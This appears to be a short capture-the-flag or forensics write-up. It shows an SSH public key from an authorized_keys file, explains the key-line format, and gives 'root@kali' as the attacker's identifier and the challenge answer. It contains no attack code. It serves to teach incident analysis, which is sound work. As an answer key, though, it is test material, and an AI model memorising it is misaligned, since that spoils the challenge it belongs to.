ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQC9l0VX90ZcnJC7iUI8NlS78uCX/u8sEtPRS7+ND8aDvxseB6qZLk74VXfxNAXf75PltXQfDvcV6892wrnlPrV0DieiP2R3Zc87IPQtQV9ntfUaSloAkWtgkOtlsf12kId3n07L21hWpeh8jRkHPAlNGSGciA3PEuWZwSC3n54LKtrHrmaIo47XmboG8ExvzETPM9RUunT6zGPR3PUUH7fxI/SxGOMnQ9NFbUWQlF2gT5zW4Ai3otUVSNrDm4O4CqnJy50TTwaxrt+5EHoSzYihIb1XeyOJl73Um8Eo+AaUL8y1mEsg0VKZMw8hPEzSUSbHDmZbPJeF2xuY2dCAXxnQfMPCTwL7nLSZTujy+3MljgeLAk6Kdb0NBvXynrY6vtG1OlxTRjNXEOwVw5JaTiTV0X4HtRGThJuR2hgTT+nYFuO840as4Ce24URDjQwBJpK65NSP3eWAiAtdfs/7nI8YHNH8C7ddqUtrmrzlNn/FAes/X6zlK3owRfoFxLo5bTDac9HFYdbI9KeUX2XMKHd6UYLie35K1uheJhv3t7TqcTgBWZT1LMTe/BfzAtNfW/TfnyjdbVtM7V8zlh+834lw0mIim+PTMd3pRxM1ABjaw5TnVdnnDU5uc8oP/6zYh51pvZs2JktJpKRHtGCEs0PTLmpsNATntPXM5fzbLkJP2w== root@kali
```
According to [this link](https://security.stackexchange.com/questions/20706/what-is-the-difference-between-authorized-keys-and-known-hosts-file-for-ssh), we have the file format of `authorized_keys`:
```
ssh-rsa {public-key-string} {comment}
```
The comment in the given file is `root@kali`, which is `username@hostname` of attacker.

**Answer:** `root@kali`
